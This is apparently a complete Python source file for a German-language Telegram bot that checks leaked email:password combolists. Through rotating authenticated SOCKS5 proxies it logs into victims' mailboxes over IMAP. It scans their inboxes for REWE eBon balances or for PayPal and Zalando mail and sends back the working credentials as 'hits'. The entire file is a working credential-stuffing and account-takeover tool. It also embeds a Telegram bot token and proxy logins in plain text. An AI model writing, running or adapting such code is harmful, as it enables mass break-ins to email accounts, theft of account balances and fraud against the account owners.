import imaplib
import email
import re
import os
import io
import time
import asyncio
import logging
import random
import socks
import socket
import ssl
from email.header import decode_header
from email.utils import parseaddr
from concurrent.futures import ThreadPoolExecutor
from collections import defaultdict

from aiogram import Bot, Dispatcher, types, F
from aiogram.filters import Command
from aiogram.types import FSInputFile, InlineKeyboardMarkup, InlineKeyboardButton, CallbackQuery
from aiohttp import web

try:
    from pypdf import PdfReader
    PDF_OK = True
except ImportError:
    try:
        from PyPDF2 import PdfReader
        PDF_OK = True
    except ImportError:
        PDF_OK = False

BOT_TOKEN = "9147312369:AAFwxL_BH0CTbot96pyhQfuARYPWZAuExoE"

# Proxys als Tupel: (Typ, IP, Port, Auth, User, Pass)
PROXIES = [
    (socks.SOCKS5, "45.38.107.97", 6014, True, "nimrboiy", "etgx3yd5aq2t"),
    (socks.SOCKS5, "198.23.243.226", 6361, True, "nimrboiy", "etgx3yd5aq2t"),
    (socks.SOCKS5, "38.154.185.97", 6370, True, "nimrboiy", "etgx3yd5aq2t"),
    (socks.SOCKS5, "191.96.254.138", 6185, True, "nimrboiy", "etgx3yd5aq2t"),
    (socks.SOCKS5, "198.46.161.42", 5092, True, "nimrboiy", "etgx3yd5aq2t"),
    (socks.SOCKS5, "64.137.10.153", 5803, True, "nimrboiy", "etgx3yd5aq2t"),
    (socks.SOCKS5, "104.164.49.38", 7693, True, "nimrboiy", "etgx3yd5aq2t"),
    (socks.SOCKS5, "23.26.71.145", 5628, True, "nimrboiy", "etgx3yd5aq2t"),
    (socks.SOCKS5, "104.239.107.47", 5699, True, "nimrboiy", "etgx3yd5aq2t"),
    (socks.SOCKS5, "23.27.208.120", 5830, True, "nimrboiy", "etgx3yd5aq2t"),
]

class ProxiedIMAP4_SSL(imaplib.IMAP4_SSL):
    def __init__(self, host='', port=imaplib.IMAP4_SSL_PORT, *, proxy=None, timeout=None):
        self.proxy = proxy
        super().__init__(host, port, timeout=timeout)

    def _create_socket(self, timeout):
        if self.proxy:
            try:
                return socks.create_connection(
                    (self.host, self.port),
                    timeout=timeout or 10,
                    proxy_type=self.proxy[0],
                    proxy_addr=self.proxy[1],
                    proxy_port=self.proxy[2],
                    proxy_username=self.proxy[4],
                    proxy_password=self.proxy[5]
                )
            except Exception as e:
                # Wenn Proxy fehlschlägt, werfe Fehler (wird in check_account gefangen)
                raise Exception(f"Proxy Error: {e}")
        return socket.create_connection((self.host, self.port), timeout=timeout)

bot = Bot(token=BOT_TOKEN)
dp = Dispatcher()

STATE = {
    "running": False, "checked": 0, "hits": 0, "bad_login": 0,
    "connect_err": 0, "no_ebon": 0, "money": 0.0,
    "total": 0, "start_time": 0,
}
RECENT_HITS = []
HITS_MEM = []
BAD_LOGIN_MEM = []
NO_EBON_MEM = []
STOP_EVENT = asyncio.Event()

USER_STATE = {}

def get_imap_server(e):
    try:
        d = e.split("@", 1)[1].lower()
    except Exception:
        return None
    fixed = {
        "web.de": "imap.web.de", "gmx.de": "imap.gmx.net",
        "gmx.net": "imap.gmx.net", "gmx.com": "imap.gmx.com",
        "t-online.de": "secureimap.t-online.de",
        "freenet.de": "mx.freenet.de", "mail.com": "imap.mail.com",
        "gmail.com": "imap.gmail.com", "googlemail.com": "imap.gmail.com",
        "yahoo.com": "imap.mail.yahoo.com", "yahoo.de": "imap.mail.yahoo.com",
        "aol.com": "imap.aol.com",
        "outlook.com": "outlook.office365.com", "outlook.de": "outlook.office365.com",
        "hotmail.com": "outlook.office365.com", "hotmail.de": "outlook.office365.com",
        "live.com": "outlook.office365.com", "live.de": "outlook.office365.com",
        "yandex.com": "imap.yandex.com", "yandex.ru": "imap.yandex.com",
        "mail.ru": "imap.mail.ru", "1und1.de": "imap.1und1.de",
        "ionos.de": "imap.ionos.de",
    }
    return fixed.get(d, "imap." + d)

def decode_str(s):
    try:
        parts = decode_header(s or "")
        out = ""
        for p, enc in parts:
            if isinstance(p, bytes):
                out += p.decode(enc or "utf-8", errors="ignore")
            else:
                out += p
        return out
    except Exception:
        return str(s or "")

def get_sender(msg):
    raw = msg.get("From", "") or ""
    try:
        raw = decode_str(raw)
    except Exception:
        pass
    name, addr = parseaddr(raw)
    return (addr or "").strip().lower()

def get_body_and_pdfs(msg):
    text = ""
    pdfs = []
    try:
        if msg.is_multipart():
            for part in msg.walk():
                ct = part.get_content_type()
                fn = part.get_filename()
                if ct in ("text/plain", "text/html"):
                    try:
                        text += part.get_payload(decode=True).decode("utf-8", errors="ignore") + "\n"
                    except Exception:
                        pass
                elif fn and fn.lower().endswith(".pdf"):
                    try:
                        pdfs.append(part.get_payload(decode=True))
                    except Exception:
                        pass
        else:
            try:
                text = msg.get_payload(decode=True).decode("utf-8", errors="ignore")
            except Exception:
                pass
    except Exception:
        pass
    return text, pdfs

def extract_pdf_text(data):
    if not PDF_OK:
        return ""
    try:
        reader = PdfReader(io.BytesIO(data))
        full = ""
        for page in reader.pages[:5]:
            try:
                full += (page.extract_text() or "") + "\n"
            except Exception:
                continue
        return full
    except Exception:
        return ""

def find_amount(text):
    if not text:
        return None
    t = text.replace("&nbsp;", " ")
    t = t.replace("&euro;", "EUR").replace("&#8364;", "EUR")
    t = t.replace("\u00a0", " ")
    t = re.sub(r"<[^>]+>", " ", t)
    t = re.sub(r"[ \t\r\n]+", " ", t)

    patterns = [
        r"Bonus[\s\-]?Guthaben[:\s]*(?:EUR)?\s*([0-9]{1,6}[.,][0-9]{2})",
        r"Bonusguthaben[:\s]*([0-9]{1,6}[.,][0-9]{2})",
        r"Aktuelles\s+Guthaben[:\s]*(?:EUR)?\s*([0-9]{1,6}[.,][0-9]{2})",
        r"Guthaben\s+betr(?:a|\u00e4)gt[:\s]*(?:EUR)?\s*([0-9]{1,6}[.,][0-9]{2})",
        r"Guthaben[:\s]+(?:EUR)?\s*([0-9]{1,6}[.,][0-9]{2})",
        r"(?:Neues|Rest|Verf(?:u|\u00fc)gbares)\s+Guthaben[:\s]*(?:EUR)?\s*([0-9]{1,6}[.,][0-9]{2})",
        r"EUR\s*([0-9]{1,6}[.,][0-9]{2})\s*(?:Bonus|Guthaben)",
        r"(?:SUMME|Gesamtbetrag|Zu\s+zahlen|Endbetrag)[:\s]*(?:EUR)?\s*([0-9]{1,6}[.,][0-9]{2})",
        r"([0-9]{1,3}[.,][0-9]{2})\s*EUR",
    ]
    for p in patterns:
        m = re.search(p, t, re.IGNORECASE)
        if m:
            try:
                v = float(m.group(1).replace(",", "."))
                if v > 0:
                    return v
            except ValueError:
                continue
    return None

def check_keywords(text, keywords):
    if not keywords or keywords.lower() == "keine":
        return True
    text_lower = text.lower()
    kw_list = [k.strip().lower() for k in keywords.split(",") if k.strip()]
    for kw in kw_list:
        if kw in text_lower:
            return True
    return False

def try_login(imap, e, p):
    user = e.split("@")[0]
    for u in (e, user):
        try:
            imap.login(u, p)
            return True
        except Exception:
            continue
    return False

def search_uids_by_target(imap, target, checker_type):
    if checker_type == "rewe":
        variants = [
            '(FROM "ebon@mailing.rewe.de")',
            '(FROM "mailing.rewe.de")',
            '(FROM "rewe.de")',
            '(FROM "rewe")',
            '(TEXT "ebon@mailing.rewe.de")',
            '(HEADER FROM "ebon")',
            '(HEADER FROM "rewe")',
        ]
    else:
        variants = [
            f'(FROM "{target}")',
            f'(TEXT "{target}")',
            f'(HEADER FROM "{target}")',
        ]
    found = set()
    for v in variants:
        try:
            r, d = imap.uid("search", None, v)
            if r == "OK" and d and d[0]:
                for uid in d[0].split():
                    found.add(uid)
        except Exception:
            continue
    return list(found)

def check_account(e, p, target, checker_type, keywords, proxy):
    if STOP_EVENT.is_set():
        return e, False, None, "STOPPED"

    server = get_imap_server(e)
    if not server:
        return e, False, None, "UNSUPPORTED"

    try:
        # Versuche mit Proxy
        if proxy:
            imap = ProxiedIMAP4_SSL(server, proxy=proxy, timeout=15)
        else:
            imap = imaplib.IMAP4_SSL(server, timeout=15)
    except Exception:
        return e, False, None, "CONNECT"

    if not try_login(imap, e, p):
        try:
            imap.logout()
        except Exception:
            pass
        return e, False, None, "BAD_LOGIN"

    try:
        st, _ = imap.select("inbox")
        if st != "OK":
            try:
                imap.logout()
            except Exception:
                pass
            return e, False, None, "SELECT_FAIL"

        uids = search_uids_by_target(imap, target, checker_type)
        try:
            uids_sorted = sorted(uids, key=lambda x: int(x), reverse=True)
        except Exception:
            uids_sorted = list(reversed(uids))

        latest_amount = None
        found_hit = False

        for uid in uids_sorted:
            if STOP_EVENT.is_set():
                break

            try:
                typ, msg_data = imap.uid("fetch", uid, "(RFC822)")
                if typ != "OK" or not msg_data or not isinstance(msg_data[0], tuple):
                    continue
                
                msg = email.message_from_bytes(msg_data[0][1])
                sender = get_sender(msg)
                if checker_type == "rewe" and sender != "ebon@mailing.rewe.de":
                    continue

                subj = decode_str(msg.get("Subject", ""))
                body, pdfs = get_body_and_pdfs(msg)
                
                if checker_type == "rewe":
                    found_hit = True
                    amt = find_amount(subj + " " + body)
                    if amt is None and pdfs:
                        for pdf in pdfs:
                            pdf_text = extract_pdf_text(pdf)
                            amt = find_amount(pdf_text)
                            if amt is not None:
                                break
                    if amt is not None and amt > 0:
                        latest_amount = amt
                        break
                else:
                    full_text = subj + " " + body
                    for pdf in pdfs:
                        full_text += "\n" + extract_pdf_text(pdf)
                        
                    if check_keywords(full_text, keywords):
                        found_hit = True
                        latest_amount = 1.0
                        break
            except Exception:
                continue

        try:
            imap.logout()
        except Exception:
            pass

        if not found_hit:
            return e, False, None, "NO_HIT"
        
        return e, True, {"email": e, "password": p, "amount": latest_amount}, None

    except Exception:
        try:
            imap.logout()
        except Exception:
            pass
        return e, False, None, "ERR"

def worker(e, p, target, checker_type, keywords, proxy):
    if STOP_EVENT.is_set():
        return

    try:
        _em, hit, data, err = check_account(e, p, target, checker_type, keywords, proxy)
    except Exception:
        STATE["checked"] += 1
        STATE["connect_err"] += 1
        return

    if STOP_EVENT.is_set():
        return

    if hit and data:
        if checker_type == "rewe":
            line = "%s:%s | REWE eBon | %.2f EUR" % (
                data["email"], data["password"], data["amount"])
        else:
            line = "%s:%s | Hit (%s)" % (
                data["email"], data["password"], keywords[:20])
                
        HITS_MEM.append(line)
        if checker_type == "rewe":
            RECENT_HITS.append((data["email"], data["amount"]))
            if len(RECENT_HITS) > 8:
                RECENT_HITS.pop(0)
            
        STATE["checked"] += 1
        STATE["hits"] += 1
        if checker_type == "rewe":
            STATE["money"] += data["amount"]
    else:
        STATE["checked"] += 1
        if err == "BAD_LOGIN":
            STATE["bad_login"] += 1
            BAD_LOGIN_MEM.append(f"{e}:{p}")
        elif err in ("NO_HIT", "NO_AMOUNT"):
            STATE["no_ebon"] += 1
            NO_EBON_MEM.append(f"{e}:{p}")
        else:
            STATE["connect_err"] += 1

async def live_stats_loop(chat_id: int, message_id: int, checker_type: str, target: str):
    while STATE["running"]:
        elapsed = time.time() - STATE["start_time"]
        cpm = (STATE["checked"] / max(1, elapsed)) * 60 if STATE["checked"] > 0 else 0.0
        hitrate = (STATE["hits"] / max(1, STATE["checked"])) * 100 if STATE["checked"] > 0 else 0.0
        rejects = STATE["bad_login"] + STATE["no_ebon"]
        
        secs = int(elapsed)
        m, s = divmod(secs, 60)
        h, m = divmod(m, 60)
        elapsed_str = f"{h}h {m}m {s}s" if h else f"{m}m {s}s"
        
        title = "REWE eBON" if checker_type == "rewe" else f"INBOXER"
        
        layout = f"""
-----------------------------
        Verkäufer119
      {title[:20]}
-----------------------------
Elapsed: {elapsed_str}
CPM: {cpm:.1f}
Checked: {STATE['checked']} / {STATE['total']}

--CHECKER-------STATS--
[+] Hits: {STATE['hits']}    [»] Hit: {hitrate:.1f}%
[-] Rej: {rejects}    [-] Err: {STATE['connect_err']}
[/] CPM: {int(cpm)}   [»] Can: {STATE['total'] - STATE['checked']}
-----------------------------
"""
        try:
            await bot.edit_message_text(
                chat_id=chat_id, 
                message_id=message_id, 
                text=f"<pre>{layout}</pre>", 
                parse_mode="HTML"
            )
        except Exception:
            pass

        await asyncio.sleep(1)

async def run_checker(chat_id: int, accounts: list, target: str, checker_type: str, keywords: str):
    global STATE, RECENT_HITS, HITS_MEM, BAD_LOGIN_MEM, NO_EBON_MEM
    
    STATE.update({
        "running": True, "checked": 0, "hits": 0, "bad_login": 0,
        "connect_err": 0, "no_ebon": 0, "money": 0.0,
        "total": len(accounts), "start_time": time.time(),
    })
    RECENT_HITS.clear()
    HITS_MEM.clear()
    BAD_LOGIN_MEM.clear()
    NO_EBON_MEM.clear()
    STOP_EVENT.clear()

    status_msg = await bot.send_message(chat_id, "<pre>Starte...</pre>", parse_mode="HTML")
    asyncio.create_task(live_stats_loop(chat_id, status_msg.message_id, checker_type, target))

    loop = asyncio.get_running_loop()
    
    with ThreadPoolExecutor(max_workers=30) as pool:
        chunk_size = 30
        for i in range(0, len(accounts), chunk_size):
            if STOP_EVENT.is_set():
                break
                
            chunk = accounts[i:i + chunk_size]
            tasks = [loop.run_in_executor(pool, worker, e, p, target, checker_type, keywords, random.choice(PROXIES)) for e, p in chunk]
            await asyncio.gather(*tasks)

    STATE["running"] = False
    await asyncio.sleep(1.5)
    await send_results(chat_id, stopped=STOP_EVENT.is_set(), checker_type=checker_type)

async def send_results(chat_id: int, stopped=False, checker_type="rewe"):
    prefix = "⏹ <b>Gestoppt!</b>" if stopped else "✅ <b>Check beendet!</b>"
    
    text = (
        f"{prefix}\n"
        f"Geprüft: {STATE['checked']} / {STATE['total']}\n"
        f"Hits: {STATE['hits']}\n"
        f"Rejects: {STATE['bad_login'] + STATE['no_ebon']}\n"
        f"Errors: {STATE['connect_err']}"
    )
    await bot.send_message(chat_id, text, parse_mode="HTML")

    if HITS_MEM:
        fn = f"hits_{int(time.time())}.txt"
        with open(fn, "w", encoding="utf-8") as f:
            f.write("\n".join(HITS_MEM))
        await bot.send_document(chat_id, FSInputFile(fn), caption="Hits.txt")
        os.remove(fn)
        
    if BAD_LOGIN_MEM:
        fn = f"bad_login_{int(time.time())}.txt"
        with open(fn, "w", encoding="utf-8") as f:
            f.write("\n".join(BAD_LOGIN_MEM))
        await bot.send_document(chat_id, FSInputFile(fn), caption="Bad_Login.txt")
        os.remove(fn)

    if NO_EBON_MEM:
        fn = f"no_ebon_{int(time.time())}.txt"
        with open(fn, "w", encoding="utf-8") as f:
            f.write("\n".join(NO_EBON_MEM))
        await bot.send_document(chat_id, FSInputFile(fn), caption="No_Hit.txt")
        os.remove(fn)

@dp.message(Command("start"))
async def cmd_start(message: types.Message):
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="REWE eBon Checker", callback_data="start_rewe")],
        [InlineKeyboardButton(text="Custom Inboxer (Zalando, PayPal etc.)", callback_data="start_custom")]
    ])
    await message.answer(
        "👋 Willkommen beim Checker!\n\n"
        "Wähle aus, was du prüfen möchtest:",
        reply_markup=kb
    )

@dp.callback_query(F.data == "start_rewe")
async def cb_rewe(callback: CallbackQuery):
    USER_STATE[callback.message.chat.id] = {"type": "rewe", "target": "ebon@mailing.rewe.de", "keywords": "", "step": 3}
    await callback.message.edit_text("🛒 <b>REWE eBon ausgewählt.</b>\nSchicke mir jetzt deine Combolist (.txt).", parse_mode="HTML")

@dp.callback_query(F.data == "start_custom")
async def cb_custom(callback: CallbackQuery):
    USER_STATE[callback.message.chat.id] = {"type": "custom", "target": None, "keywords": "", "step": 1}
    await callback.message.edit_text("📦 <b>Custom Inboxer ausgewählt (Schritt 1/2).</b>\n\nSchreibe mir jetzt die Ziel-Email oder Domain (z.B. <code>service@zalando-lounge.de</code>).", parse_mode="HTML")

@dp.message(F.text & ~F.text.startswith("/"))
async def handle_custom_text(message: types.Message):
    state = USER_STATE.get(message.chat.id)
    if not state or state["type"] != "custom":
        return
        
    if state["step"] == 1:
        state["target"] = message.text.strip().lower()
        state["step"] = 2
        await message.answer(f"🎯 Ziel gesetzt: <code>{state['target']}</code>\n\n<b>Schritt 2/2:</b>\nSchreibe jetzt die Keywords, die in der Mail oder im PDF stehen müssen (z.B. <code>SEPA, Bestellung, Rechnung</code>).\n\nWenn er nur nach dem Absender suchen soll, schreibe <code>keine</code>.", parse_mode="HTML")
        
    elif state["step"] == 2:
        state["keywords"] = message.text.strip()
        state["step"] = 3
        await message.answer(f"🔑 Keywords gesetzt: <code>{state['keywords']}</code>\n\nSchicke mir jetzt deine Combolist (.txt).", parse_mode="HTML")

@dp.message(Command("stop"))
async def cmd_stop(message: types.Message):
    global STOP_EVENT
    if not STATE["running"]:
        await message.answer("⚠️ Es läuft aktuell kein Check.")
        return
    
    STOP_EVENT.set()
    await message.answer("⏹ <b>Stop-Signal gesendet.</b> Warte auf verbleibende Threads...", parse_mode="HTML")

@dp.message(F.document)
async def handle_document(message: types.Message):
    if STATE["running"]:
        await message.answer("⚠️ Es läuft bereits ein Check. Bitte warte oder tippe /stop.")
        return

    if not message.document.file_name.endswith(".txt"):
        await message.answer("⚠️ Bitte schicke eine <code>.txt</code> Datei.", parse_mode="HTML")
        return

    state = USER_STATE.get(message.chat.id)
    if not state or state.get("step") != 3:
        await message.answer("⚠️ Bitte wähle zuerst über /start einen Checker aus und fülle die Schritte aus.")
        return

    await message.answer("📥 Datei empfangen, lade herunter...")
    
    file_path = f"temp_{message.document.file_id}.txt"
    await bot.download(message.document, destination=file_path)

    with open(file_path, "r", encoding="utf-8", errors="ignore") as f:
        raw = [l.strip() for l in f if ":" in l]

    accounts = []
    for l in raw:
        pp = l.split(":", 1)
        if len(pp) == 2:
            accounts.append((pp[0].strip(), pp[1].strip()))

    os.remove(file_path)

    if not accounts:
        await message.answer("⚠️ Die Datei enthält keine gültigen Accounts.")
        return

    asyncio.create_task(run_checker(message.chat.id, accounts, state["target"], state["type"], state["keywords"]))

async def health_check(request):
    return web.Response(text="Bot is running")

async def start_health_server():
    app = web.Application()
    app.router.add_get("/", health_check)
    runner = web.AppRunner(app)
    await runner.setup()
    port = int(os.getenv("PORT", 8080))
    site = web.TCPSite(runner, "0.0.0.0", port)
    await site.start()
    logging.info(f"Health check server läuft auf Port {port}")

async def main():
    logging.basicConfig(level=logging.INFO)
    print("Bot startet...", flush=True)
    
    try:
        asyncio.create_task(start_health_server())
        print("Health check server gestartet.", flush=True)
        await dp.start_polling(bot)
    except Exception as e:
        print(f"KRITISCHER FEHLER BEIM START: {e}", flush=True)
        import traceback
        traceback.print_exc()

if __name__ == "__main__":
    asyncio.run(main())
